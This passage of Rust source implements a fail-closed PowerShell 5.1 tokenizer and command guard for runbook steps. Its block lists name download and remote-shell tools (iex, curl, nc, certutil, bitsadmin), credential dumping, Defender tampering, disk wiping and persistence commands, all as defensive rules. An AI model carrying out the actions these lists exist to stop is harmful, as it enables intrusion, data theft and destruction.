use std::path::Path;

use super::model::{Level, RunbookItem, Shell};

#[derive(Clone, Debug, PartialEq, Eq)]
pub enum GuardDecision {
    Allow {
        requires_confirm: bool,
        heavy_timeout: bool,
    },
    Block {
        reason: String,
    },
}

impl GuardDecision {
    pub fn is_allowed(&self) -> bool {
        matches!(self, Self::Allow { .. })
    }
}

/// Plan-time safety check applied before saving a runbook version.
/// PowerShell steps undergo full fail-closed structural inspection;
/// `cmd` steps (copy-only under Option A) are checked against critical destructive redlines.
pub fn validate_plan_item(
    item: &RunbookItem,
    plan_level: Level,
    kit_root: Option<&Path>,
) -> Result<(), String> {
    match item.shell {
        Shell::Powershell => match inspect_powershell(&item.command, plan_level, kit_root) {
            GuardDecision::Allow { .. } => Ok(()),
            GuardDecision::Block { reason } => Err(reason),
        },
        Shell::Cmd => inspect_cmd_redlines(&item.command, kit_root),
    }
}

/// Execution-time safety check (second stage). Enforces Option A (`PowerShell` only)
/// and runs full fail-closed Windows PowerShell 5.1 structural inspection.
pub fn inspect_for_execution(
    item: &RunbookItem,
    plan_level: Level,
    kit_root: Option<&Path>,
) -> GuardDecision {
    if item.shell != Shell::Powershell {
        return GuardDecision::Block {
            reason: "cmd 步骤仅支持复制与导出，不提供卡片内执行".into(),
        };
    }
    inspect_powershell(&item.command, plan_level, kit_root)
}

/// Extracts the primary executable stem of the first stage in a PowerShell command
/// (used by `exec.rs` for exit-code classification instead of fragile substring checks).
pub fn primary_command_stems(command: &str) -> Vec<String> {
    let Ok(tokens) = tokenize_ps51(command.trim()) else {
        return Vec::new();
    };
    let mut stems = Vec::new();
    for statement in split_tokens(&tokens, |t| matches!(t, Token::Semicolon)) {
        for stage in split_tokens(statement, |t| matches!(t, Token::Pipe)) {
            let head = stage.iter().find(|t| !matches!(t, Token::Redirect { .. }));
            if let Some(Token::Word {
                value,
                quoted: QuoteKind::Unquoted,
                ..
            }) = head
            {
                let lower = value.to_ascii_lowercase();
                let basename = command_basename(&lower);
                let stem = basename.strip_suffix(".exe").unwrap_or(basename);
                stems.push(stem.to_owned());
            }
        }
    }
    stems
}

/// Pure-Rust fail-closed Windows PowerShell 5.1 lexer and structural safety guard.
pub fn inspect_powershell(
    command: &str,
    plan_level: Level,
    kit_root: Option<&Path>,
) -> GuardDecision {
    let trimmed = command.trim();
    if trimmed.is_empty() {
        return block("命令不能为空");
    }
    if command.chars().any(|c| {
        matches!(c, '\r' | '\n' | '\0' | '\u{85}' | '\u{2028}' | '\u{2029}')
            || (c.is_control() && c != '\t')
    }) {
        return block("命令包含不允许的换行或控制字符");
    }

    let tokens = match tokenize_ps51(trimmed) {
        Ok(tokens) => tokens,
        Err(reason) => return block(reason),
    };
    if tokens.is_empty() {
        return block("命令解析结果为空");
    }

    let mut requires_confirm = plan_level == Level::Confirm;
    let mut heavy_timeout = false;

    if let Err(reason) = inspect_token_stream(
        &tokens,
        kit_root,
        &mut requires_confirm,
        &mut heavy_timeout,
        0,
    ) {
        return block(reason);
    }

    GuardDecision::Allow {
        requires_confirm,
        heavy_timeout,
    }
}

fn block(reason: impl Into<String>) -> GuardDecision {
    GuardDecision::Block {
        reason: reason.into(),
    }
}

#[derive(Clone, Debug, PartialEq, Eq)]
enum Token {
    Word {
        raw: String,
        value: String,
        quoted: QuoteKind,
    },
    Pipe,
    Semicolon,
    Redirect {
        op: String,
    },
    Block(Vec<Token>),
    Paren(Vec<Token>),
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum QuoteKind {
    Unquoted,
    Single,
    Double,
}

fn is_ps_dash(c: char) -> bool {
    matches!(c, '-' | '\u{2013}' | '\u{2014}' | '\u{2015}')
}

fn tokenize_ps51(input: &str) -> Result<Vec<Token>, String> {
    // Windows PowerShell treats typographic quotes as delimiters too. Keep the
    // supported grammar unambiguous rather than inspecting them as literal text.
    if input.contains([
        '\u{2018}', '\u{2019}', '\u{201A}', '\u{201B}', '\u{201C}', '\u{201D}', '\u{201E}',
    ]) {
        return Err("命令请使用 ASCII 单引号或双引号，避免 PowerShell 解析歧义".into());
    }
    let chars: Vec<char> = input.chars().collect();
    let mut i = 0usize;
    let mut out = Vec::new();
    tokenize_slice(&chars, &mut i, None, &mut out, 0)?;
    Ok(out)
}

fn tokenize_slice(
    chars: &[char],
    i: &mut usize,
    closing: Option<char>,
    out: &mut Vec<Token>,
    depth: usize,
) -> Result<(), String> {
    if depth > 8 {
        return Err("命令嵌套层级过深，默认拒绝执行".into());
    }

    while *i < chars.len() {
        let ch = chars[*i];
        if ch.is_whitespace() {
            *i += 1;
            continue;
        }
        if Some(ch) == closing {
            *i += 1;
            return Ok(());
        }

        // Reject block comments and unquoted comments.
        if ch == '<' && *i + 1 < chars.len() && chars[*i + 1] == '#' {
            return Err("禁用块注释 <# ... #> 语法".into());
        }
        if ch == '#' {
            return Err("单行命令禁止使用未加引号的注释符号 #".into());
        }

        // Reject here-strings and subexpressions/array expressions.
        if ch == '@' && *i + 1 < chars.len() && matches!(chars[*i + 1], '\'' | '"' | '(') {
            return Err("禁用 Here-String 与数组子表达式 @() 语法".into());
        }
        if ch == '$' && *i + 1 < chars.len() && chars[*i + 1] == '(' {
            return Err("禁用子表达式求值 $() 语法".into());
        }

        // Reject backticks outside quotes.
        if ch == '`' {
            return Err("禁用命令外反引号转义混淆".into());
        }

        // Reject PS 7+ pipeline chains (`&&`, `||`) and call/background operator (`&`).
        if ch == '&' {
            if *i + 1 < chars.len() && chars[*i + 1] == '&' {
                return Err("Windows PowerShell 5.1 不支持 && 管道链，请拆分为独立步骤".into());
            }
            return Err("禁用调用运算符或后台运算符 &".into());
        }
        if ch == '|' {
            if *i + 1 < chars.len() && chars[*i + 1] == '|' {
                return Err("Windows PowerShell 5.1 不支持 || 管道链，请拆分为独立步骤".into());
            }
            out.push(Token::Pipe);
            *i += 1;
            continue;
        }
        if ch == '?' && *i + 1 < chars.len() && chars[*i + 1] == '?' {
            return Err("Windows PowerShell 5.1 不支持 ?? 空合并运算符".into());
        }

        if ch == ';' {
            out.push(Token::Semicolon);
            *i += 1;
            continue;
        }

        // Stop-parsing token `--%` (including Unicode dashes accepted by PS 5.1, with any following char).
        if is_ps_dash(ch)
            && *i + 2 < chars.len()
            && is_ps_dash(chars[*i + 1])
            && chars[*i + 2] == '%'
        {
            return Err("禁用停止解析符 --%".into());
        }

        // Redirections: `>`, `>>`, `2>`, `2>>`, `*>`, `2>&1`, etc.
        if let Some((op, next_i)) = try_parse_redirect(chars, *i) {
            out.push(Token::Redirect { op });
            *i = next_i;
            continue;
        }

        if ch == '{' {
            *i += 1;
            let mut inner = Vec::new();
            tokenize_slice(chars, i, Some('}'), &mut inner, depth + 1)?;
            out.push(Token::Block(inner));
            continue;
        }
        if ch == '}' {
            return Err("命令包含未匹配的右花括号 }".into());
        }

        if ch == '(' {
            *i += 1;
            let mut inner = Vec::new();
            tokenize_slice(chars, i, Some(')'), &mut inner, depth + 1)?;
            out.push(Token::Paren(inner));
            continue;
        }
        if ch == ')' {
            return Err("命令包含未匹配的右括号 )".into());
        }

        if ch == '\'' {
            let (raw, value) = read_single_quoted(chars, i)?;
            out.push(Token::Word {
                raw,
                value,
                quoted: QuoteKind::Single,
            });
            continue;
        }
        if ch == '"' {
            let (raw, value) = read_double_quoted(chars, i)?;
            out.push(Token::Word {
                raw,
                value,
                quoted: QuoteKind::Double,
            });
            continue;
        }

        let word = read_bare_word(chars, i, closing)?;
        out.push(word);
    }

    if let Some(expected) = closing {
        return Err(format!("命令存在未闭合的 {expected} 括号"));
    }
    Ok(())
}

fn try_parse_redirect(chars: &[char], i: usize) -> Option<(String, usize)> {
    let mut j = i;
    if matches!(chars[j], '1'..='6' | '*') {
        if j + 1 < chars.len() && chars[j + 1] == '>' {
            j += 1;
        } else {
            return None;
        }
    }
    if chars[j] != '>' {
        return None;
    }
    j += 1;
    if j < chars.len() && chars[j] == '>' {
        j += 1;
    }
    if j + 1 < chars.len() && chars[j] == '&' && chars[j + 1].is_ascii_digit() {
        j += 2;
    }
    let op: String = chars[i..j].iter().collect();
    Some((op, j))
}

fn read_single_quoted(chars: &[char], i: &mut usize) -> Result<(String, String), String> {
    let start = *i;
    *i += 1;
    let mut value = String::new();
    while *i < chars.len() {
        let c = chars[*i];
        if c == '\'' {
            if *i + 1 < chars.len() && chars[*i + 1] == '\'' {
                value.push('\'');
                *i += 2;
                continue;
            }
            *i += 1;
            let raw: String = chars[start..*i].iter().collect();
            return Ok((raw, value));
        }
        value.push(c);
        *i += 1;
    }
    Err("命令存在未闭合的单引号".into())
}

fn read_double_quoted(chars: &[char], i: &mut usize) -> Result<(String, String), String> {
    let start = *i;
    *i += 1;
    let mut value = String::new();
    while *i < chars.len() {
        let c = chars[*i];
        if c == '`' {
            if *i + 1 >= chars.len() {
                return Err("双引号字符串尾部存在悬空反引号".into());
            }
            let next = chars[*i + 1];
            match next {
                'n' => value.push('\n'),
                'r' => value.push('\r'),
                't' => value.push('\t'),
                '0' => return Err("禁用双引号字符串内的空字符转义".into()),
                other => value.push(other),
            }
            *i += 2;
            continue;
        }
        if c == '$' && *i + 1 < chars.len() && chars[*i + 1] == '(' {
            return Err("禁用双引号字符串内的子表达式求值 $()".into());
        }
        if c == '"' {
            if *i + 1 < chars.len() && chars[*i + 1] == '"' {
                value.push('"');
                *i += 2;
                continue;
            }
            *i += 1;
            let raw: String = chars[start..*i].iter().collect();
            return Ok((raw, value));
        }
        value.push(c);
        *i += 1;
    }
    Err("命令存在未闭合的双引号".into())
}

fn read_bare_word(chars: &[char], i: &mut usize, closing: Option<char>) -> Result<Token, String> {
    let start = *i;
    let mut value = String::new();
    let mut saw_double_quote = false;
    let mut saw_unquoted_chars = false;
    while *i < chars.len() {
        let c = chars[*i];
        if c.is_whitespace() || Some(c) == closing {
            break;
        }
        if matches!(c, '|' | ';' | '&' | '(' | ')' | '{' | '}' | '>') {
            break;
        }
        if c == '`' {
            return Err("禁用命令外反引号转义混淆".into());
        }
        if c == '$' && *i + 1 < chars.len() && chars[*i + 1] == '(' {
            return Err("禁用子表达式求值 $() 语法".into());
        }
        if c == '?' && *i + 1 < chars.len() && chars[*i + 1] == '?' {
            return Err("Windows PowerShell 5.1 不支持 ?? 空合并运算符".into());
        }
        if is_ps_dash(c)
            && *i + 2 < chars.len()
            && is_ps_dash(chars[*i + 1])
            && chars[*i + 2] == '%'
        {
            return Err("禁用停止解析符 --%".into());
        }
        if c == '\'' {
            let (_, inner) = read_single_quoted(chars, i)?;
            value.push_str(&inner);
            continue;
        }
        if c == '"' {
            saw_double_quote = true;
            let (_, inner) = read_double_quoted(chars, i)?;
            value.push_str(&inner);
            continue;
        }
        saw_unquoted_chars = true;
        value.push(c);
        *i += 1;
    }
    let raw: String = chars[start..*i].iter().collect();
    if raw.contains("::") {
        return Err("禁用直接调用 .NET 静态类型成员或提供程序前缀 ::".into());
    }
    let quoted = if !saw_unquoted_chars && saw_double_quote {
        QuoteKind::Double
    } else {
        QuoteKind::Unquoted
    };
    Ok(Token::Word { raw, value, quoted })
}

fn inspect_token_stream(
    tokens: &[Token],
    kit_root: Option<&Path>,
    requires_confirm: &mut bool,
    heavy_timeout: &mut bool,
    depth: usize,
) -> Result<(), String> {
    if depth > 8 {
        return Err("命令嵌套层级过深，默认拒绝执行".into());
    }
    for statement in split_tokens(tokens, |t| matches!(t, Token::Semicolon)) {
        if statement.is_empty() {
            continue;
        }
        let stages = split_tokens(statement, |t| matches!(t, Token::Pipe));
        if stages.iter().any(|s| s.is_empty()) {
            return Err("管道符号 | 两侧缺少有效命令".into());
        }

        // Check whether any downstream stage in this pipeline is a destructive/mutating sink.
        let mut upstream_paths: Vec<(String, QuoteKind)> = Vec::new();
        let mut upstream_has_implicit_source = false;

        for (stage_idx, stage) in stages.iter().enumerate() {
            let stage_info = inspect_stage(
                stage,
                stage_idx > 0,
                &upstream_paths,
                upstream_has_implicit_source,
                kit_root,
                requires_confirm,
                heavy_timeout,
                depth,
            )?;
            if let Some(source) = stage_info.produced_paths {
                if source.is_empty() {
                    upstream_has_implicit_source = true;
                } else {
                    upstream_paths.extend(source);
                }
            }
        }
    }
    Ok(())
}

struct StageAuditInfo {
    /// If this stage emits filesystem paths to the pipeline (e.g. `Get-ChildItem`, `Get-Item`, `Write-Output`),
    /// records the explicit path arguments (empty vec means implicit current dir / unknown source).
    produced_paths: Option<Vec<(String, QuoteKind)>>,
}

fn split_tokens<F>(tokens: &[Token], pred: F) -> Vec<&[Token]>
where
    F: Fn(&Token) -> bool,
{
    let mut parts = Vec::new();
    let mut start = 0usize;
    for (idx, tok) in tokens.iter().enumerate() {
        if pred(tok) {
            parts.push(&tokens[start..idx]);
            start = idx + 1;
        }
    }
    parts.push(&tokens[start..]);
    parts
}

#[allow(clippy::too_many_arguments)]
fn inspect_stage(
    stage: &[Token],
    is_piped_in: bool,
    upstream_paths: &[(String, QuoteKind)],
    upstream_has_implicit_source: bool,
    kit_root: Option<&Path>,
    requires_confirm: &mut bool,
    heavy_timeout: &mut bool,
    depth: usize,
) -> Result<StageAuditInfo, String> {
    check_stage_tokens_global(stage, kit_root)?;

    let cleaned = inspect_and_strip_redirections(stage, kit_root, requires_confirm)?;
    if cleaned.is_empty() {
        return Err("命令缺少可执行主体".into());
    }

    // Reject PS 7+ ternary operator `? ... : ...` within a stage (unless `?` is the piped-in Where-Object alias).
    if has_ternary_operator(&cleaned, is_piped_in) {
        return Err("Windows PowerShell 5.1 不支持三元运算符 ? :".into());
    }

    let head = cleaned[0];
    let (head_raw, head_val, head_quoted) = match head {
        Token::Word { raw, value, quoted } => (raw.as_str(), value.as_str(), *quoted),
        Token::Paren(_) => {
            return Err("禁用括号表达式作为命令入口".into());
        }
        Token::Block(_) => {
            return Err("禁用裸脚本块作为命令入口".into());
        }
        Token::Pipe | Token::Semicolon | Token::Redirect { .. } => {
            return Err("命令结构无效".into());
        }
    };

    if head_quoted != QuoteKind::Unquoted {
        return Err("禁用引号字符串充当命令名".into());
    }
    if head_raw.contains(['$', '\'', '"']) {
        return Err("禁用变量、引号拼接或动态表达式充当命令名".into());
    }
    if head_raw == "." {
        return Err("禁用点源执行运算符 .".into());
    }
    if head_raw.starts_with('[') {
        return Err("禁用 .NET 类型转换与静态调用作为命令入口".into());
    }

    let head_lower = head_val.to_ascii_lowercase();
    for ext in [
        ".ps1", ".bat", ".cmd", ".vbs", ".vbe", ".js", ".jse", ".hta", ".wsf", ".wsh",
    ] {
        if head_lower.ends_with(ext) {
            return Err(format!("禁止直接执行外部脚本文件（{ext}）"));
        }
    }

    if head_lower.starts_with("\\\\")
        || head_lower.starts_with("http://")
        || head_lower.starts_with("https://")
    {
        return Err("禁止从网络或 UNC 路径直接执行程序".into());
    }

    let basename = command_basename(&head_lower);
    let stem = basename.strip_suffix(".exe").unwrap_or(basename);
    let args = &cleaned[1..];

    // Enforce PS 5.1 compatibility on cmdlet flags.
    for arg in args {
        if let Token::Word { value, .. } = arg {
            let lower = value.to_ascii_lowercase();
            let flag = lower.trim_start_matches(is_ps_dash);
            if lower.starts_with(is_ps_dash) && flag == "parallel" {
                return Err("Windows PowerShell 5.1 不支持 ForEach-Object -Parallel".into());
            }
            if lower.starts_with(is_ps_dash) && flag == "asbytestream" {
                return Err("Windows PowerShell 5.1 不支持 -AsByteStream 参数".into());
            }
        }
    }

    // Bare `sc` in PowerShell is alias for `Set-Content`, not `sc.exe`.
    if basename == "sc" {
        return Err(
            "PowerShell 中裸写 sc 会触发 Set-Content 别名，请改用 Stop-Service / Set-Service 或显式写 sc.exe"
                .into(),
        );
    }

    // Reject control-flow keywords, script/function definitions, CWD/drive pivots, dynamic eval,
    // nested shells, LOLBins, destructive aliases, and disk/account/security tampering.
    match stem {
        // Control flow & script definitions (matches SKILL.md:48; blocks smuggling inside `if`/`for`/`function`)
        "if" | "else" | "elseif" | "switch" | "for" | "while" | "do" | "until" | "try"
        | "catch" | "finally" | "trap" | "function" | "filter" | "workflow" | "class" | "param"
        | "return" | "throw" | "exit" | "break" | "continue" => {
            return Err(format!(
                "单步命令禁止使用控制流或函数定义关键字（{head_val}），请拆分为独立命令步骤"
            ));
        }

        "foreach" if !is_piped_in => {
            return Err(
                "单步命令禁止使用 foreach 循环语句，请使用管道 ForEach-Object 或拆分为独立步骤"
                    .into(),
            );
        }

        // CWD / PSDrive pivot commands (prevent `;` chaining relative paths into protected directories)
        "cd" | "chdir" | "sl" | "set-location" | "pushd" | "push-location" | "popd"
        | "pop-location" | "new-psdrive" | "ndr" | "mount" | "subst" => {
            return Err(format!(
                "禁止切换工作目录或挂载临时驱动器（{head_val}），请直接传入完整绝对路径"
            ));
        }

        // Dynamic evaluation / reflection / COM / remoting / arbitrary process spawning / variable mutation
        "iex" | "invoke-expression" | "icm" | "invoke-command" | "ii" | "invoke-item"
        | "start-process" | "saps" | "start" | "start-job" | "sajb" | "start-threadjob"
        | "invoke-wmimethod" | "iwmi" | "invoke-cimmethod" | "icim" | "add-type" | "new-object"
        | "set-alias" | "sal" | "new-alias" | "nal" | "enable-psremoting" | "enter-pssession"
        | "new-pssession" | "invoke-pssession" | "set-variable" | "sv" | "set" | "new-variable"
        | "nv" | "remove-variable" | "rv" => {
            return Err(format!(
                "禁止使用动态求值、COM/.NET 创建、变量修改或进程派生命令（{head_val}）"
            ));
        }

        // Nested shells & script hosts (`wsl` is handled separately so official management commands pass)
        "powershell" | "powershell_ise" | "pwsh" | "cmd" | "conhost" | "bash" | "wscript"
        | "cscript" | "mshta" | "rundll32" | "regsvr32" | "forfiles" | "pcalua" | "cmstp"
        | "installutil" | "regasm" | "regsvcs" | "msbuild" | "csc" | "vbc" | "hh" | "regedit" => {
            return Err(format!("禁止嵌套调用外部解释器或脚本宿主（{head_val}）"));
        }

        // Remote download / transfer / exfiltration tools
        "iwr" | "invoke-webrequest" | "irm" | "invoke-restmethod" | "curl" | "wget"
        | "start-bitstransfer" | "bitsadmin" | "ftp" | "tftp" | "ssh" | "scp" | "sftp" | "nc"
        | "ncat" | "netcat" => {
            return Err(format!(
                "禁止在 Runbook 中执行网络下载或远程连接命令（{head_val}）"
            ));
        }

        // Destructive & mutating aliases (require explicit canonical cmdlets)
        "ri" | "del" | "erase" | "rd" | "rm" | "rmdir" | "mv" | "move" | "mi" | "ren" | "rni"
        | "clc" | "ac" | "si" | "ni" | "sp" | "rp" | "spsv" | "spps" | "kill" => {
            return Err(format!(
                "禁止使用短别名（{head_val}），请改用完整标准 PowerShell 命令（如 Remove-Item / Move-Item / Rename-Item / Stop-Service）"
            ));
        }

        // Disk / partition / volume / BitLocker destructive tools
        "format"
        | "format-volume"
        | "clear-disk"
        | "initialize-disk"
        | "remove-partition"
        | "diskpart"
        | "disable-bitlocker"
        | "remove-bitlockerkeyprotector" => {
            return Err(format!("命中高危磁盘或加密破坏红线（{head_val}）"));
        }

        // Power / reboot commands would kill cst-server mid-session
        "shutdown" | "restart-computer" | "stop-computer" => {
            return Err(
                "禁止在卡片内直接关机或重启系统，请改为提示队员在操作完成后手动重启".into(),
            );
        }

        // Account / privilege persistence (`schtasks` handled below so read-only `/query` is allowed)
        "add-localgroupmember"
        | "new-localuser"
        | "register-scheduledtask"
        | "at"
        | "ntdsutil"
        | "procdump" => {
            return Err(format!(
                "禁止执行账户提权、计划任务持久化或凭据转储命令（{head_val}）"
            ));
        }

        // Defender tampering
        "set-mppreference" | "add-mppreference" => {
            return Err("禁止关闭系统安全防护或添加安全排除路径".into());
        }

        _ => {}
    }

    let arg_words = collect_arg_words(args);
    let arg_lowers: Vec<String> = arg_words.iter().map(|w| w.to_ascii_lowercase()).collect();
    let mut produced_paths: Option<Vec<(String, QuoteKind)>> = None;

    match stem {
        "get-childitem" | "gci" | "dir" | "ls" | "get-item" | "gi" => {
            let paths = extract_path_arguments(args);
            for (p, q) in &paths {
                if is_kit_secret_path(p, kit_root, *q) {
                    return Err("禁止读取工具包敏感配置与凭据目录".into());
                }
            }
            produced_paths = Some(paths);
        }
        "write-output" | "echo" => {
            produced_paths = Some(extract_path_arguments(args));
        }
        "foreach-object" | "%" | "foreach" => {
            // Reject PS 3+ member-name invocation of destructive/exec methods (e.g. `... | ForEach-Object Delete`)
            let has_block = args.iter().any(|t| matches!(t, Token::Block(_)));
            if !has_block {
                for w in &arg_lowers {
                    if !w.starts_with('-') && is_dangerous_member_name(w) {
                        return Err(format!(
                            "禁止通过 ForEach-Object 直接调用破坏性或执行类成员方法（{w}）"
                        ));
                    }
                }
            }
        }
        "certutil" => {
            if arg_lowers.iter().any(|a| {
                a.contains("urlcache")
                    || a.contains("decode")
                    || a.contains("encode")
                    || a.contains("split")
                    || a.contains("http://")
                    || a.contains("https://")
            }) {
                return Err("禁止使用 certutil 下载远程文件或编解码载荷".into());
            }
        }
        "msiexec" => {
            if arg_lowers
                .iter()
                .any(|a| a.contains("http://") || a.contains("https://") || a.starts_with("\\\\"))
            {
                return Err("禁止使用 msiexec 从远端 URL 或网络共享安装".into());
            }
            *requires_confirm = true;
        }
        "wmic" => {
            if arg_lowers.iter().any(|a| {
                a == "call"
                    || a == "create"
                    || a == "delete"
                    || a.starts_with("/node:")
                    || a.starts_with("/format:")
            }) {
                return Err("禁止使用 wmic 创建进程、删除对象、加载远端样式或远程执行".into());
            }
        }
        "bcdedit" => {
            if arg_lowers.iter().any(|a| {
                a == "/delete"
                    || a == "/import"
                    || a == "/createstore"
                    || a == "testsigning"
                    || a == "nointegritychecks"
            }) {
                return Err("命中启动配置高危修改红线（bcdedit /delete 或关闭签名校验）".into());
            }
            if arg_lowers.iter().any(|a| a == "/deletevalue")
                && !arg_lowers.iter().any(|a| a == "safeboot")
            {
                return Err("bcdedit /deletevalue 仅允许恢复 safeboot 启动项".into());
            }
            if arg_lowers.iter().any(|a| {
                a.starts_with("/set") || a.starts_with("/delete") || a.starts_with("/default")
            }) {
                *requires_confirm = true;
            }
        }
        "wsl" => {
            let has_exec = arg_lowers
                .iter()
                .any(|a| matches!(a.as_str(), "-e" | "--exec" | "--"));
            let has_readonly = arg_lowers.iter().any(|a| {
                matches!(
                    a.as_str(),
                    "-l" | "--list" | "--status" | "-v" | "--version" | "-h" | "--help"
                )
            });
            let has_manage = arg_lowers.iter().any(|a| {
                matches!(
                    a.as_str(),
                    "--shutdown"
                        | "-t"
                        | "--terminate"
                        | "--manage"
                        | "--export"
                        | "--import"
                        | "--import-in-place"
                        | "--update"
                        | "-s"
                        | "--set-default"
                        | "--set-default-version"
                        | "--set-version"
                        | "--unregister"
                        | "--mount"
                        | "--unmount"
                )
            });
            if has_exec || (!has_readonly && !has_manage) {
                return Err(
                    "禁止通过 wsl 直接派生任意 Linux 命令，请使用 wsl --shutdown / --manage / --list 等官方管理命令"
                        .into(),
                );
            }
            if has_manage {
                *requires_confirm = true;
            }
            if arg_lowers.iter().any(|a| {
                matches!(
                    a.as_str(),
                    "--manage" | "--export" | "--import" | "--import-in-place" | "--update"
                )
            }) {
                *heavy_timeout = true;
            }
        }
        "schtasks" => {
            let is_query = arg_lowers.iter().any(|a| a == "/query")
                && !arg_lowers.iter().any(|a| {
                    matches!(
                        a.as_str(),
                        "/create" | "/delete" | "/change" | "/run" | "/end"
                    )
                });
            if !is_query {
                return Err(
                    "禁止通过 schtasks 创建或变更计划任务，仅允许 schtasks /query 只读查询或改用 Disable-ScheduledTask"
                        .into(),
                );
            }
        }
        "manage-bde" => {
            let mutates_protectors = arg_lowers.iter().any(|a| a == "-protectors")
                && (!arg_lowers.iter().any(|a| a == "-get")
                    || arg_lowers.iter().any(|a| {
                        matches!(a.as_str(), "-add" | "-delete" | "-disable" | "-enable")
                    }));
            if mutates_protectors
                || arg_lowers
                    .iter()
                    .any(|a| a == "-off" || a == "-forcerecovery" || a == "-delete")
            {
                return Err(
                    "BitLocker 解锁、解密与保护器修改请使用内置 bitlocker 工具，Runbook 仅支持 manage-bde -status / -protectors -get 等只读备份"
                        .into(),
                );
            }
        }
        "vssadmin" | "wbadmin" => {
            if arg_lowers.iter().any(|a| a == "delete" || a == "resize") {
                return Err(format!("禁止删除系统卷影副本或备份（{head_val}）"));
            }
        }
        "cipher" => {
            if arg_lowers.iter().any(|a| a.starts_with("/w")) {
                return Err("禁止使用 cipher /w 擦除可用磁盘空间".into());
            }
        }
        "net" | "net1" => {
            if arg_lowers.iter().any(|a| a == "user" || a == "localgroup") {
                return Err("禁止通过 net user / net localgroup 修改系统账户或权限组".into());
            }
            if arg_lowers.iter().any(|a| a == "stop") {
                *requires_confirm = true;
            }
        }
        "sc" => {
            // Reached only for explicit `sc.exe` (bare `sc` already blocked above).
            if arg_lowers
                .iter()
                .any(|a| a == "create" || a.starts_with("binpath="))
            {
                return Err("禁止通过 sc.exe 创建服务或修改服务可执行路径 binPath".into());
            }
            *requires_confirm = true;
        }
        "reg" => {
            if arg_lowers.iter().any(|a| a == "save" || a == "export")
                && arg_lowers.iter().any(|a| is_sensitive_hive_backup_key(a))
            {
                return Err("禁止导出系统 SAM / SECURITY / SYSTEM 凭据根配置单元".into());
            }
            if arg_lowers
                .iter()
                .any(|a| matches!(a.as_str(), "add" | "delete" | "import" | "restore"))
            {
                *requires_confirm = true;
            }
        }
        "takeown" | "icacls" => {
            for arg in args {
                if let Token::Word { value, quoted, .. } = arg
                    && !value.starts_with('/')
                    && !value.starts_with('-')
                {
                    check_destructive_target_path(value, *quoted, kit_root, false)?;
                }
            }
            *requires_confirm = true;
        }
        "remove-item" | "clear-content" | "set-content" | "move-item" | "rename-item"
        | "set-item" | "clear-item" => {
            let is_rename = stem == "rename-item";
            let targets = extract_path_arguments(args);
            if is_piped_in {
                if upstream_has_implicit_source || (upstream_paths.is_empty() && targets.is_empty())
                {
                    return Err(format!(
                        "管道输入至 {head_val} 时，上游命令必须显式指定安全的目标路径"
                    ));
                }
                for (up, uq) in upstream_paths {
                    check_destructive_target_path(up, *uq, kit_root, is_rename)?;
                }
            } else if targets.is_empty() {
                return Err(format!("{head_val} 必须显式指定目标路径"));
            }
            for (target, q) in &targets {
                check_destructive_target_path(target, *q, kit_root, is_rename)?;
            }
            *requires_confirm = true;
        }
        "out-file" | "add-content" | "tee-object" | "tee" => {
            let targets = extract_path_arguments(args);
            if targets.is_empty() {
                return Err(format!("{head_val} 必须显式指定输出文件路径"));
            }
            for (target, q) in &targets {
                check_backup_write_target_path(target, *q, kit_root)?;
            }
            *requires_confirm = true;
        }
        "clear-recyclebin" => {
            *requires_confirm = true;
        }
        "copy-item" | "cp" | "cpi" => {
            let paths = extract_path_arguments(args);
            for (target, q) in &paths {
                if is_kit_secret_path(target, kit_root, *q) {
                    return Err("禁止读取或复制工具包敏感配置与凭据目录".into());
                }
            }
            // Also guard copy destination (second positional or explicit -Destination) against protected dirs.
            if paths.len() >= 2 {
                let (dst, dq) = &paths[paths.len() - 1];
                check_backup_write_target_path(dst, *dq, kit_root)?;
                *requires_confirm = true;
            }
        }
        "get-content" | "gc" | "cat" | "type" | "select-string" | "sls" => {
            for (target, q) in extract_path_arguments(args) {
                if is_kit_secret_path(&target, kit_root, q) {
                    return Err("禁止读取工具包敏感配置与凭据目录".into());
                }
            }
        }
        "import-module" | "ipmo" => {
            for arg in &arg_words {
                if !arg.starts_with('-')
                    && (arg.contains('\\')
                        || arg.contains('/')
                        || arg.contains("http://")
                        || arg.contains("https://"))
                {
                    return Err("禁止从外部路径或网络导入 PowerShell 模块".into());
                }
            }
        }
        "robocopy" => {
            let positional: Vec<(&str, QuoteKind)> = args
                .iter()
                .filter_map(|t| match t {
                    Token::Word { value, quoted, .. }
                        if !value.starts_with('/') && !value.starts_with('-') =>
                    {
                        Some((value.as_str(), *quoted))
                    }
                    _ => None,
                })
                .collect();
            let destructive_mode = arg_lowers.iter().any(|a| a == "/mir" || a == "/purge");
            if destructive_mode {
                if let Some((dst, dq)) = positional.get(1) {
                    check_destructive_target_path(dst, *dq, kit_root, false)?;
                }
                *requires_confirm = true;
            }
        }
        "set-itemproperty" | "new-itemproperty" | "remove-itemproperty" | "clear-itemproperty" => {
            *requires_confirm = true;
        }
        "new-item" => {
            if arg_lowers
                .iter()
                .any(|a| a.starts_with("hk") || a.starts_with("registry::"))
            {
                *requires_confirm = true;
            }
        }
        "stop-service" | "set-service" | "stop-process" | "taskkill" => {
            *requires_confirm = true;
        }
        "pnputil" => {
            if arg_lowers.iter().any(|a| {
                a.contains("delete")
                    || a.contains("remove")
                    || a.contains("disable")
                    || a.contains("uninstall")
            }) {
                *requires_confirm = true;
            }
        }
        "remove-appxpackage"
        | "remove-appxprovisionedpackage"
        | "uninstall-package"
        | "set-executionpolicy" => {
            *requires_confirm = true;
        }
        "winget" => {
            if arg_lowers
                .iter()
                .any(|a| matches!(a.as_str(), "uninstall" | "install" | "upgrade"))
            {
                *requires_confirm = true;
            }
        }
        "netsh" => {
            let is_readonly_show = arg_lowers.iter().take(3).any(|a| a == "show")
                && !arg_lowers
                    .iter()
                    .any(|a| matches!(a.as_str(), "set" | "add" | "delete" | "reset"));
            if !is_readonly_show {
                *requires_confirm = true;
            }
        }
        "powercfg" => {
            if arg_lowers.iter().any(|a| {
                a == "off"
                    || a == "/restoredefaultschemes"
                    || a == "/delete"
                    || a == "-d"
                    || a == "/setactive"
            }) {
                *requires_confirm = true;
            }
        }
        "dism" => {
            *heavy_timeout = true;
            if arg_lowers.iter().any(|a| {
                a.contains("startcomponentcleanup")
                    || a.contains("resetbase")
                    || a.contains("restorehealth")
                    || a.contains("remove-")
                    || a.contains("disable-feature")
            }) {
                *requires_confirm = true;
            }
        }
        "sfc" | "chkdsk" | "defrag" | "compact" | "cleanmgr" | "optimize-vhd" | "repair-volume"
        | "optimize-volume" => {
            *heavy_timeout = true;
